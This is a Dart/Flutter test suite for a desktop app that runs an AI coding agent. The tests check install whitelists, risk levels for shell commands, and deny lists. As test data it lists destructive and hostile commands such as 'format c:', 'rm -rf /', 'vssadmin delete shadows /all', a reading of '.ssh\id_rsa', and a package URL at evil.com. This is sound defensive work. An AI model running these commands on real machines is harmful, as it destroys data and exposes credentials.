// Версия 1.5: уровни доступа директора.
import 'dart:async';
import 'dart:convert';

import 'package:flutter_test/flutter_test.dart';
import 'package:material_ui/material_ui.dart';
import 'package:path/path.dart' as p;
import 'package:pult_studii/app/app.dart';
import 'package:pult_studii/models/models.dart';
import 'package:pult_studii/models/safety.dart';
import 'package:pult_studii/services/app_storage.dart';
import 'package:pult_studii/services/claude_runner.dart';
import 'package:pult_studii/services/git_service.dart';
import 'package:pult_studii/services/process_runner.dart';
import 'package:pult_studii/services/remote_control.dart';
import 'package:pult_studii/state/app_controller.dart';
import 'package:pult_studii/state/chat_controller.dart';

import 'fakes.dart';

const _alphaReadme = '''
| Имя | Папка | Тип | Этап | Ветка | Создан |
|---|---|---|---|---|---|
| Альфа | [`alpha`](alpha/) | Сайт | Разработка | `alpha` | 2026-11-01 |
''';

const _sid = '11111111-2222-3333-4444-555555555555';
const _init = '{"type":"system","subtype":"init","session_id":"$_sid"}';
const _resultInstall =
    '{"type":"result","subtype":"success","is_error":false,"result":"Нужен Git","session_id":"$_sid","permission_denials":[{"tool_name":"Bash","tool_input":{"command":"winget install --id Git.Git -e"}}]}';
const _resultPubAdd =
    '{"type":"result","subtype":"success","is_error":false,"result":"Нужен пакет","session_id":"$_sid","permission_denials":[{"tool_name":"Bash","tool_input":{"command":"flutter pub add http"}}]}';
const _resultOk =
    '{"type":"result","subtype":"success","is_error":false,"result":"ok","session_id":"$_sid"}';

final _wt = p.join(p.dirname('C:\\ai'), 'ai-studio-wt', 'alpha');

ProcResult _handler(String exe, List<String> args, String? cwd) {
  final k = args.join(' ');
  if (args.length == 1 && args.first == '--version') {
    return ProcResult(0, '$exe version 1.0\n');
  }
  if (k == 'auth status') return const ProcResult(0);
  if (k == 'remote get-url origin') {
    return const ProcResult(0, 'https://github.com/dom/ai-studio.git\n');
  }
  if (k.startsWith('branch -r')) {
    return const ProcResult(0, 'origin/main\norigin/alpha\n');
  }
  if (k == 'show origin/main:projects/README.md') {
    return const ProcResult(0, sampleReadme);
  }
  if (k == 'show origin/alpha:projects/README.md') {
    return const ProcResult(0, _alphaReadme);
  }
  if (k.startsWith('show ')) return const ProcResult(128, '', 'fatal');
  if (k == 'branch --show-current') return const ProcResult(0, 'alpha\n');
  if (k.startsWith('rev-parse --verify --quiet origin/')) {
    return const ProcResult(0, 'fff0000\n');
  }
  if (k.startsWith('api ')) {
    return const ProcResult(1, '', 'gh: Not Found (HTTP 404)');
  }
  return const ProcResult(0);
}

Future<void> _settle(WidgetTester t) async {
  for (var i = 0; i < 20; i++) {
    await t.pump(const Duration(milliseconds: 50));
  }
}

Future<(ChatController, FakeProc, StateRepo)> _makeChat() async {
  final storage = MemoryStorage(
    state: {'repoPath': 'C:\\ai'},
    readme: sampleReadme,
  );
  final proc = FakeProc((exe, args, cwd) {
    final k = args.join(' ');
    if (k == 'worktree list --porcelain') {
      return ProcResult(
          0,
          'worktree C:\\ai\nHEAD aaa\nbranch refs/heads/ai-office\n\n'
          'worktree $_wt\nHEAD bbb\nbranch refs/heads/alpha\n\n');
    }
    if (k == 'rev-parse HEAD') return const ProcResult(0, 'eee0000\n');
    if (k == 'rev-parse --verify --quiet origin/alpha') {
      return const ProcResult(0, 'fff0000\n');
    }
    return const ProcResult(0);
  });
  final state = StateRepo(storage);
  await state.load();
  final git = GitService(proc, storage)..repoPath = 'C:\\ai';
  final chat = ChatController(
    slug: 'alpha',
    title: 'Альфа',
    rc: RemoteControl(proc),
    git: git,
    claude: ClaudeRunner(proc),
    state: state,
    storage: storage,
    onTurnDone: () async {},
  );
  await chat.open();
  return (chat, proc, state);
}

Future<(AppController, MemoryStorage)> _startApp(
  WidgetTester tester,
  Size size, {
  Map<String, dynamic>? extra,
  DateTime Function()? clock,
}) async {
  tester.view.physicalSize = size;
  tester.view.devicePixelRatio = 1;
  addTearDown(tester.view.reset);
  final storage = MemoryStorage(
      state: {'repoPath': 'C:\\ai-studio', ...?extra}, readme: _alphaReadme);
  final controller = AppController(
      proc: FakeProc(_handler),
      storage: storage,
      downloadsDir: 'C:\\Downloads',
      autoRefresh: null,
      clock: clock);
  await tester.pumpWidget(RubkaApp(controller: controller));
  controller.init();
  await _settle(tester);
  return (controller, storage);
}

void main() {
  group('parseInstall', () {
    test('проходят команды из белого списка', () {
      for (final c in [
        'winget install --id Git.Git -e',
        'winget install Git.Git --silent --scope user',
        'npm i left-pad',
        'npm install -g @scope/pkg@1.2.3',
        'py -m pip install requests',
        'pip install requests==2.0 --user',
        'python -m pip install -U requests',
        'flutter pub add http',
        'flutter pub get',
        'dart pub upgrade',
      ]) {
        expect(parseInstall(c), isNotNull, reason: c);
      }
    });

    test('не проходят составные, кавычки, адреса, пути, лишние флаги', () {
      for (final c in [
        'winget install x && del /s c:',
        'winget install x; del y',
        'winget install x | more',
        'winget install "x"',
        "winget install 'x'",
        'winget install x > out.txt',
        'winget install x < in.txt',
        'winget install x\nrm -rf y',
        'winget install --id Git.Git --source evil',
        'winget install --scope machine x',
        'npm install http://evil.com/x.tgz',
        'npm install git:evil/x',
        'npm install file:../x',
        'npm install ./local',
        'npm install --foo x',
        'npx create-foo --evil',
        'npx create-foo', // npx — только «опасно» с галочкой
        'npx --yes create-foo',
        'npm install', // без пакетов: скрипты проекта
        'npm exec foo',
        'pip install -r req.txt',
        'pip install --index-url http://x y',
        'pip install C:\\x\\y.whl',
        'python -m pip install https://x/y.whl',
        'flutter pub add ../path',
        'flutter pub get extra',
        'dart pub add',
        'rm -rf build',
        'curl http://x',
        '',
      ]) {
        expect(parseInstall(c), isNull, reason: c);
      }
    });

    test('правило: точное, проходит проверку', () {
      final r = parseInstall('winget  install --id Git.Git')!;
      expect(r.command, 'winget install --id Git.Git');
      expect(r.rule, 'Bash(winget install --id Git.Git)'); // точное, без *
      expect(r.what, 'Git.Git');
      expect(isSafeInstallRule(r.rule), isTrue);
      expect(isSafeInstallRule('Bash(rm *)'), isFalse);
      expect(isSafeInstallRule('Bash(winget install x && del y*)'), isFalse);
      expect(isSafeInstallRule('Bash(winget install *)'), isFalse);
      expect(isSafeInstallRule('Bash(winget install --id Git.Git*)'), isFalse);
      expect(isSafeInstallRule(r.rule), isTrue);
      expect(parseInstall('npm i left-pad')!.rule, 'Bash(npm i left-pad)');
      expect(parseInstall('npm i left-pad')!.canAlways, isFalse);
      expect(parseInstall('pip install requests')!.canAlways, isFalse);
      expect(parseInstall('winget install Git.Git')!.canAlways, isFalse);
    });
  });

  group('StateRepo: уровень доступа', () {
    final now = DateTime(2026, 11, 28, 12);

    Future<StateRepo> repo(Map<String, dynamic> s) async {
      final r = StateRepo(MemoryStorage(state: s));
      await r.load();
      return r;
    }

    test('нет поля после обновления -> install', () async {
      final r = await repo({});
      expect(r.accessLevel, AccessLevel.install);
    });

    test('мусор -> install; normal читается', () async {
      expect((await repo({'accessLevel': 'root'})).accessLevel,
          AccessLevel.install);
      expect((await repo({'accessLevel': 'normal'})).accessLevel,
          AccessLevel.normal);
    });

    test('сохранённый full из старой версии -> install', () async {
      expect((await repo({'accessLevel': 'full'})).accessLevel,
          AccessLevel.install);
      final next = now.add(const Duration(hours: 1));
      final r = await repo(
          {'accessLevel': 'full', 'fullUntil': next.toIso8601String()});
      expect(r.accessLevel, AccessLevel.install);
    });
  });

  group('ClaudeRunner.buildArgs', () {
    test('install и normal: acceptEdits, --allowedTools, запреты', () {
      for (final l in [AccessLevel.install, AccessLevel.normal]) {
        final a = ClaudeRunner.buildArgs(
            prompt: 'hi', allowedTools: ['Bash(git *)'], level: l);
        expect(a, containsAllInOrder(['--permission-mode', 'acceptEdits']));
        expect(a, contains('--allowedTools'));
        expect(a, contains('--disallowedTools'));
        expect(a, isNot(contains('bypassPermissions')));
        expect(a, isNot(contains('--dangerously-skip-permissions')));
        for (final t in ClaudeRunner.catastrophicTools) {
          expect(a, contains(t));
        }
      }
    });
  });

  group('плитка установки (контроллер)', () {
    test('install: отказ на установку -> MsgKind.install', () async {
      final (chat, proc, _) = await _makeChat();
      proc.queue.add(FakeRunning([_init, _resultInstall]));
      await chat.send('поставь git');
      final m = chat.messages.last;
      expect(m.kind, MsgKind.install);
      expect(m.install!.what, 'Git.Git');
    });

    test('normal: обычная карточка отказа', () async {
      final (chat, proc, state) = await _makeChat();
      await state.setAccessLevel(AccessLevel.normal);
      proc.queue.add(FakeRunning([_init, _resultInstall]));
      await chat.send('поставь git');
      expect(chat.messages.last.kind, MsgKind.denial);
    });

    test('«Разрешить»: правило только на этот ход', () async {
      final (chat, proc, state) = await _makeChat();
      proc.queue.add(FakeRunning([_init, _resultInstall]));
      await chat.send('поставь git');
      final m = chat.messages.last;
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowInstallOnce(m);
      expect(proc.started.last,
          contains('Bash(winget install --id Git.Git -e)'));
      expect(state.allowedTools('alpha'), isEmpty);
      expect(m.resolved, isTrue);
    });

    test('«Всегда»: правило сохраняется (flutter pub add)', () async {
      final (chat, proc, state) = await _makeChat();
      proc.queue.add(FakeRunning([_init, _resultPubAdd]));
      await chat.send('добавь http');
      final m = chat.messages.last;
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowInstallAlways(m);
      expect(state.allowedTools('alpha'), ['Bash(flutter pub add http)']);
      expect(proc.started.last, contains('Bash(flutter pub add http)'));
    });

    test('winget: «Всегда» не сохраняет правило', () async {
      final (chat, proc, state) = await _makeChat();
      proc.queue.add(FakeRunning([_init, _resultInstall]));
      await chat.send('поставь git');
      final m = chat.messages.last;
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowInstallAlways(m);
      expect(state.allowedTools('alpha'), isEmpty);
    });

    test('«Отказать»: директору уходит текст отказа', () async {
      final (chat, proc, state) = await _makeChat();
      proc.queue.add(FakeRunning([_init, _resultInstall]));
      await chat.send('поставь git');
      final m = chat.messages.last;
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.denyInstall(m);
      expect(proc.started.last[2], 'Установку не разрешаю: Git.Git');
      expect(state.allowedTools('alpha'), isEmpty);
      expect(m.resolved, isTrue);
      expect(m.outcome, 'Отказано');
    });
  });

  group('интерфейс на 960x600', () {
    testWidgets('плитка установки: три кнопки, без переполнения',
        (tester) async {
      final (c, _) = await _startApp(tester, const Size(960, 600));
      await tester.tap(find.byKey(const Key('project-alpha')));
      await _settle(tester);
      final chat = c.chats['alpha']!;
      final proc = c.proc as FakeProc;
      proc.queue.add(FakeRunning(const [_init, _resultPubAdd]));
      unawaited(chat.send('добавь http'));
      await _settle(tester);
      expect(find.byKey(const Key('install-tile')), findsOneWidget);
      expect(find.byKey(const Key('install-once')), findsOneWidget);
      expect(find.byKey(const Key('install-always')), findsOneWidget);
      expect(find.byKey(const Key('install-deny')), findsOneWidget);
      expect(tester.takeException(), isNull);
    });

    testWidgets('две карточки доступа, переключение', (tester) async {
      final (c, storage) = await _startApp(tester, const Size(960, 600));
      await tester.tap(find.byKey(const Key('btn-setup')));
      await _settle(tester);
      await tester.tap(find.byKey(const Key('step-4')));
      await _settle(tester);
      await tester.ensureVisible(find.byKey(const Key('access-install')));
      await _settle(tester);
      expect(find.byKey(const Key('access-normal')), findsOneWidget);
      expect(find.byKey(const Key('access-install')), findsOneWidget);
      expect(tester.takeException(), isNull);

      await tester.tap(find.byKey(const Key('access-normal')));
      await _settle(tester);
      expect(c.accessLevel, AccessLevel.normal);
      expect(storage.state['accessLevel'], 'normal');
      expect(tester.takeException(), isNull);
    });
  });

  group('classifyRisk', () {
    const dirs = ['C:\\ai', 'C:\\ai-studio-wt'];
    RiskLevel bash(String c) =>
        classifyRisk('Bash', {'command': c}, studioDirs: dirs).level;

    test('обычные команды', () {
      for (final c in [
        'git status',
        'flutter test',
        'ls build',
        'dir',
        'npm run build',
        'type C:\\ai\\README.md',
        'echo hi',
        'gh run list',
        'git diff --stat',
      ]) {
        expect(bash(c), RiskLevel.normal, reason: c);
      }
    });

    test('незнакомые команды — «опасно» (инверсия)', () {
      for (final c in [
        'Get-Service',
        'sc query wuauserv',
        'winget install --id Git.Git -e',
        'mkdir out',
        'git clone https://github.com/x/y',
        'setx PATH x',
        'git push origin alpha',
        'python scripts/merge_pr.py',
        'npm run foo',
      ]) {
        expect(bash(c), RiskLevel.dangerous, reason: c);
      }
    });

    test('опасные команды', () {
      for (final c in [
        'rm -rf build',
        'del foo.txt',
        'sc stop wuauserv',
        'net start spooler',
        'powershell -c ls',
        'pwsh x.ps1',
        'curl http://x',
        'iwr http://x',
        'takeown /f x',
        'icacls x /grant a:F',
        'schtasks /query',
        'taskkill /im x.exe',
        'Stop-Service foo',
        'type C:\\Users\\me\\x.txt',
        'git commit -m x && del y',
      ]) {
        expect(bash(c), RiskLevel.dangerous, reason: c);
      }
    });

    test('катастрофические команды', () {
      for (final c in [
        'format c:',
        'diskpart',
        'bcdedit /set x y',
        'rm -rf /',
        'del /s /q C:\\',
        'rd /s /q C:\\Windows',
        'vssadmin delete shadows /all',
        'cipher /w:C:',
        'reg delete HKLM\\Software\\x /f',
        'Remove-Item -Recurse -Force C:\\',
        'gh repo delete x',
        'dir && format d:',
        'reg add HKCU\\Software\\x /v a',
        'git push --force origin x',
        'gh auth login',
        'gh secret set X',
        'echo \$(whoami)', // нечистая и не обычная
        'dir > out.txt',
      ]) {
        expect(bash(c), RiskLevel.catastrophic, reason: c);
      }
    });

    test('описание простыми словами', () {
      final r = classifyRisk('Bash', {'command': 'sc stop foo'});
      expect(r.what, 'изменить службу Windows');
      expect(r.why, isNotEmpty);
      expect(r.shown, 'sc stop foo');
      expect(classifyRisk('Bash', {'command': 'git status'}).what,
          'работа с git');
    });

    test('другие инструменты', () {
      final web = classifyRisk('WebFetch', {'url': 'https://pub.dev/packages/x'});
      expect(web.level, RiskLevel.normal);
      expect(web.alwaysRule, 'WebFetch(domain:pub.dev)');
      expect(web.onceRule, 'WebFetch(domain:pub.dev)');
      final search = classifyRisk('WebSearch', {'query': 'flutter'});
      expect(search.onceRule, 'WebSearch');
      expect(search.alwaysRule, isNull);
      final inside = classifyRisk('Read', {'file_path': 'C:\\ai\\a.txt'},
          studioDirs: dirs);
      expect(inside.level, RiskLevel.normal);
      expect(inside.alwaysRule, 'Read(//c/ai/a.txt)');
      expect(inside.onceRule, 'Read(//c/ai/a.txt)');
      final outsideRead = classifyRisk('Read', {'file_path': 'D:\\x\\a.txt'},
          studioDirs: dirs);
      expect(outsideRead.level, RiskLevel.normal);
      expect(outsideRead.alwaysRule, isNull);
      expect(
          classifyRisk('Write', {'file_path': 'D:\\x\\a.txt'}, studioDirs: dirs)
              .level,
          RiskLevel.dangerous);
      expect(
          classifyRisk('Read', {'file_path': 'C:\\Users\\me\\.ssh\\id_rsa'},
                  studioDirs: dirs)
              .level,
          RiskLevel.dangerous);
      final foo = classifyRisk('Foo', const {});
      expect(foo.onceRule, 'Foo');
      expect(foo.alwaysRule, isNull);
    });

    test('точное правило «Всегда»', () {
      expect(classifyRisk('Bash', {'command': 'git status'}).alwaysRule,
          'Bash(git status)');
      for (final c in ['dir > out.txt', 'echo a & echo b', 'dir | more', 'dir ^x']) {
        expect(hasShellSpecial(c), isTrue, reason: c);
        expect(classifyRisk('Bash', {'command': c}).alwaysRule, isNull,
            reason: c);
      }
      expect(classifyRisk('Bash', {'command': 'rm -rf x'}).alwaysRule, isNull);
      expect(isSafeAnyRule('Bash(git status)'), isTrue);
      expect(isSafeAnyRule('Bash(del x)'), isFalse);
      expect(isSafeAnyRule('Bash(dir > x)'), isFalse);
      expect(isSafeAnyRule('WebFetch(domain:pub.dev)'), isTrue);
      expect(isSafeAnyRule('WebFetch(domain:a b)'), isFalse);
    });

    test('matchingCatastrophic', () {
      expect(matchingCatastrophic('Bash', {'command': 'format d:'}),
          ['Bash(format*)']);
      expect(matchingCatastrophic('Bash', {'command': 'git status'}), isEmpty);
      expect(matchingCatastrophic('Read', {'file_path': 'x'}), isEmpty);
    });
  });

  group('buildArgs: катастрофический список на всех уровнях', () {
    test('install и normal: шаблоны никогда не снимаются', () {
      for (final l in AccessLevel.values) {
        final a = ClaudeRunner.buildArgs(
            prompt: 'hi', allowedTools: ['Bash(git status)'], level: l);
        for (final t in ClaudeRunner.catastrophicTools) {
          expect(a, contains(t), reason: '$l $t');
        }
      }
      final inst = ClaudeRunner.buildArgs(
          prompt: 'hi', allowedTools: [], level: AccessLevel.install);
      expect(inst, isNot(contains('Bash(rm *)')));
      final norm = ClaudeRunner.buildArgs(
          prompt: 'hi', allowedTools: [], level: AccessLevel.normal);
      expect(norm, contains('Bash(rm *)'));
    });
  });

  group('плитка «Директор хочет» (контроллер)', () {
    String denial(String tool, Map<String, dynamic> input) =>
        '{"type":"result","subtype":"success","is_error":false,"result":"x",'
        '"session_id":"$_sid","permission_denials":'
        '[{"tool_name":"$tool","tool_input":${jsonEncode(input)}}]}';

    Future<(ChatController, FakeProc, StateRepo)> asked(String tool,
        Map<String, dynamic> input,
        {AccessLevel level = AccessLevel.install}) async {
      final (chat, proc, state) = await _makeChat();
      await state.setAccessLevel(level);
      proc.queue.add(FakeRunning([_init, denial(tool, input)]));
      await chat.send('сделай');
      return (chat, proc, state);
    }

    test('обычный: один раз, Всегда, Отказать', () async {
      final (chat, proc, state) = await asked('Bash', {'command': 'ls build'});
      final m = chat.messages.last;
      expect(m.kind, MsgKind.ask);
      expect(m.risk!.level, RiskLevel.normal);
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowAskOnce(m);
      expect(proc.started.last, contains('Bash(ls build)'));
      expect(state.allowedTools('alpha'), isEmpty);
      expect(m.resolved, isTrue);

      final (chat2, proc2, state2) =
          await asked('Bash', {'command': 'ls build'});
      final m2 = chat2.messages.last;
      proc2.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat2.allowAskAlways(m2);
      expect(state2.allowedTools('alpha'), ['Bash(ls build)']);
      expect(proc2.started.last, contains('Bash(ls build)'));

      final (chat3, proc3, _) = await asked('Bash', {'command': 'ls build'});
      proc3.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat3.denyAsk(chat3.messages.last);
      expect(proc3.started.last[2], startsWith('Не разрешаю'));
      expect(chat3.messages.any((x) => x.outcome == 'Отказано'), isTrue);
    });

    List<List<String>> cmdRuns(FakeProc proc) => proc.runs
        .where((r) => r.first.toLowerCase().endsWith('cmd.exe'))
        .toList();

    test('спецсимволы: «Всегда» нет, команду выполняет AI Studio', () async {
      final (chat, proc, state) =
          await asked('Bash', {'command': 'ls && setx a b'});
      final m = chat.messages.last;
      expect(m.kind, MsgKind.ask);
      expect(m.risk!.onceRule, isNull);
      expect(m.risk!.execCommand, 'ls && setx a b');
      expect(m.risk!.level, RiskLevel.dangerous); // незнакомая часть
      final before = proc.started.length;
      await chat.allowAskAlways(m);
      expect(state.allowedTools('alpha'), isEmpty);
      expect(m.resolved, isFalse);
      expect(m.text, isNotEmpty);
      expect(proc.started.length, before);
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowAskOnce(m);
      expect(cmdRuns(proc), isEmpty); // опасное — без галочки нельзя
      await chat.allowAskOnce(m, ack: true);
      final runs = cmdRuns(proc);
      expect(runs, hasLength(1));
      expect(runs.single.sublist(1), ['/d', '/s', '/c', 'ls && setx a b']);
      expect(proc.started.last[2],
          startsWith('Я выполнил команду: ls && setx a b. Вывод: '));
      expect(proc.started.last, isNot(contains('Bash(ls && setx a b)')));
      expect(state.allowedTools('alpha'), isEmpty);
      expect(m.outcome, 'Выполнено AI Studio');
    });

    test('опасный: только после галочки, «Всегда» нельзя', () async {
      final (chat, proc, state) =
          await asked('Bash', {'command': 'sc stop foo'});
      final m = chat.messages.last;
      expect(m.risk!.level, RiskLevel.dangerous);
      final before = proc.started.length;
      await chat.allowAskOnce(m);
      expect(proc.started.length, before);
      await chat.allowAskAlways(m);
      expect(state.allowedTools('alpha'), isEmpty);
      expect(m.resolved, isFalse);
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowAskOnce(m, ack: true);
      expect(proc.started.last, contains('Bash(sc stop foo)'));
      expect(state.allowedTools('alpha'), isEmpty);
    });

    test('катастрофический: «ДА», выполняет AI Studio, шаблоны не снимаются',
        () async {
      final (chat, proc, state) =
          await asked('Bash', {'command': 'format d:'});
      final m = chat.messages.last;
      expect(m.risk!.level, RiskLevel.catastrophic);
      expect(proc.started.last, contains('Bash(format*)'));
      final before = proc.started.length;
      await chat.allowAskOnce(m, ack: true, typed: 'нет');
      await chat.allowAskOnce(m, ack: true);
      expect(proc.started.length, before);
      expect(cmdRuns(proc), isEmpty);
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowAskOnce(m, typed: 'ДА');
      final runs = cmdRuns(proc);
      expect(runs.single.sublist(1), ['/d', '/s', '/c', 'format d:']);
      final a = proc.started.last;
      expect(a[2], startsWith('Я выполнил команду: format d:. Вывод: '));
      // запреты на месте, правила на команду нет
      expect(a, contains('Bash(format*)'));
      expect(a, contains('Bash(diskpart*)'));
      expect(a, isNot(contains('Bash(format d:)')));
      expect(state.allowedTools('alpha'), isEmpty);
    });

    test('вывод команды обрезается до 4000 символов', () async {
      final (chat, proc, _) = await asked('Bash', {'command': 'ls && setx a b'});
      proc.handler = (exe, args, cwd) => exe.toLowerCase().endsWith('cmd.exe')
          ? ProcResult(0, 'x' * 9000)
          : const ProcResult(0);
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowAskOnce(chat.messages.last, ack: true);
      final prompt = proc.started.last[2];
      final out = prompt.substring(prompt.indexOf('Вывод: ') + 7);
      expect(out.length, lessThanOrEqualTo(4000));
      expect(out, endsWith('…'));
    });

    test('WebFetch: правило по домену', () async {
      final (chat, proc, state) =
          await asked('WebFetch', {'url': 'https://pub.dev/packages/http'});
      final m = chat.messages.last;
      expect(m.risk!.alwaysRule, 'WebFetch(domain:pub.dev)');
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowAskAlways(m);
      expect(state.allowedTools('alpha'), ['WebFetch(domain:pub.dev)']);
      expect(proc.started.last, contains('WebFetch(domain:pub.dev)'));
    });

    test('force-push: «ДА», выполняет AI Studio, шаблоны остаются', () async {
      final (chat, proc, _) =
          await asked('Bash', {'command': 'git push origin main --force'});
      final m = chat.messages.last;
      expect(m.kind, MsgKind.ask);
      expect(m.risk!.level, RiskLevel.catastrophic);
      expect(proc.started.last, contains('Bash(git push * --force*)'));
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowAskOnce(m, typed: 'да');
      expect(cmdRuns(proc).single.last, 'git push origin main --force');
      final a = proc.started.last;
      expect(a, contains('Bash(git push --force*)'));
      expect(a, contains('Bash(git push -f*)'));
      expect(a, isNot(contains('bypassPermissions')));
    });

    test('опасный со спецсимволами: после галочки, без «Всегда»', () async {
      final (chat, proc, state) =
          await asked('Bash', {'command': 'del a.tmp && ls'});
      final m = chat.messages.last;
      expect(m.risk!.level, RiskLevel.dangerous);
      expect(m.risk!.alwaysRule, isNull);
      await chat.allowAskOnce(m);
      expect(cmdRuns(proc), isEmpty);
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowAskOnce(m, ack: true);
      expect(cmdRuns(proc).single.last, 'del a.tmp && ls');
      expect(state.allowedTools('alpha'), isEmpty);
    });

    test('Read: правило с путём, «Всегда» сохраняется с путём', () async {
      final (chat, proc, state) =
          await asked('Read', {'file_path': 'C:\\ai\\docs\\a.md'});
      final m = chat.messages.last;
      expect(m.risk!.onceRule, 'Read(//c/ai/docs/a.md)');
      expect(m.risk!.alwaysRule, 'Read(//c/ai/docs/a.md)');
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowAskAlways(m);
      expect(state.allowedTools('alpha'), ['Read(//c/ai/docs/a.md)']);
      expect(proc.started.last, contains('Read(//c/ai/docs/a.md)'));
      expect(proc.started.last, isNot(contains('Read')));
    });

    test('Task: показан JSON ввода, «Всегда» нет', () async {
      final (chat, proc, state) =
          await asked('Task', {'prompt': 'сделай что-то'});
      final m = chat.messages.last;
      expect(m.risk!.shown, contains('сделай что-то'));
      expect(m.risk!.alwaysRule, isNull);
      expect(m.risk!.level, RiskLevel.dangerous);
      await chat.allowAskAlways(m);
      expect(state.allowedTools('alpha'), isEmpty);
      expect(m.resolved, isFalse);
      await chat.allowAskOnce(m); // без галочки нельзя
      expect(m.resolved, isFalse);
      proc.queue.add(FakeRunning(const [_init, _resultOk]));
      await chat.allowAskOnce(m, ack: true);
      expect(proc.started.last, contains('Task'));
    });
  });

  group('плитка «Директор хочет» на 960x600', () {
    String denial(String cmd) =>
        '{"type":"result","subtype":"success","is_error":false,"result":"x",'
        '"session_id":"$_sid","permission_denials":'
        '[{"tool_name":"Bash","tool_input":${jsonEncode({'command': cmd})}}]}';

    Future<void> open(WidgetTester tester, String cmd) async {
      final (c, _) = await _startApp(tester, const Size(960, 600));
      await tester.tap(find.byKey(const Key('project-alpha')));
      await _settle(tester);
      final proc = c.proc as FakeProc;
      proc.queue.add(FakeRunning([_init, denial(cmd)]));
      unawaited(c.chats['alpha']!.send('сделай'));
      await _settle(tester);
      expect(find.byKey(const Key('ask-tile')), findsOneWidget);
    }

    bool onceEnabled(WidgetTester t) =>
        t.widget<FilledButton>(find.byKey(const Key('ask-once'))).onPressed !=
        null;

    testWidgets('обычный', (tester) async {
      await open(tester, 'ls build');
      expect(find.byKey(const Key('ask-title-normal')), findsOneWidget);
      expect(onceEnabled(tester), isTrue);
      expect(find.byKey(const Key('ask-always')), findsOneWidget);
      expect(find.byKey(const Key('ask-deny')), findsOneWidget);
      expect(find.byKey(const Key('ask-ack')), findsNothing);
      expect(tester.takeException(), isNull);
    });

    testWidgets('опасный: галочка «Понимаю риск»', (tester) async {
      await open(tester, 'sc stop foo');
      expect(find.byKey(const Key('ask-title-dangerous')), findsOneWidget);
      expect(find.byKey(const Key('ask-always')), findsNothing);
      expect(onceEnabled(tester), isFalse);
      await tester.tap(find.byKey(const Key('ask-ack')));
      await _settle(tester);
      expect(onceEnabled(tester), isTrue);
      expect(tester.takeException(), isNull);
    });

    testWidgets('катастрофический: слово ДА', (tester) async {
      await open(tester, 'rd /s /q C:\\Windows');
      expect(find.byKey(const Key('ask-title-catastrophic')), findsOneWidget);
      expect(find.byKey(const Key('ask-always')), findsNothing);
      expect(onceEnabled(tester), isFalse);
      await tester.enterText(find.byKey(const Key('ask-yes-field')), 'ДА');
      await _settle(tester);
      expect(onceEnabled(tester), isTrue);
      expect(tester.takeException(), isNull);
    });

    testWidgets('длинная команда со спецсимволами: без переполнения',
        (tester) async {
      await open(tester,
          'powershell -Command "Get-ChildItem C:\\Users | Out-File C:\\x\\out.txt" && echo ${'очень-длинный-аргумент ' * 12}');
      expect(find.byKey(const Key('ask-ack')), findsOneWidget);
      expect(tester.takeException(), isNull);
    });

    testWidgets('очень длинная команда: счётчик символов и прокрутка',
        (tester) async {
      await open(tester, 'ls ${'очень-длинный-аргумент ' * 40}');
      expect(find.textContaining('симв.'), findsOneWidget);
      expect(tester.takeException(), isNull);
    });

    testWidgets('спецсимволы: плитка говорит, что выполнит AI Studio',
        (tester) async {
      await open(tester, 'dir > out.txt');
      expect(find.textContaining('выполнит сама AI Studio'), findsOneWidget);
      expect(find.byKey(const Key('ask-always')), findsNothing);
      expect(find.byKey(const Key('ask-once')), findsOneWidget);
      expect(tester.takeException(), isNull);
    });

    testWidgets('карточки доступа: новые названия', (tester) async {
      await _startApp(tester, const Size(960, 600));
      await tester.tap(find.byKey(const Key('btn-setup')));
      await _settle(tester);
      await tester.tap(find.byKey(const Key('step-4')));
      await _settle(tester);
      await tester.ensureVisible(find.byKey(const Key('access-install')));
      await _settle(tester);
      expect(find.text('Обычный'), findsWidgets);
      expect(find.text('Всё с моим разрешением (советую)'), findsOneWidget);
      expect(find.text('Полный доступ на время'), findsNothing);
      expect(tester.takeException(), isNull);
    });
  });
}
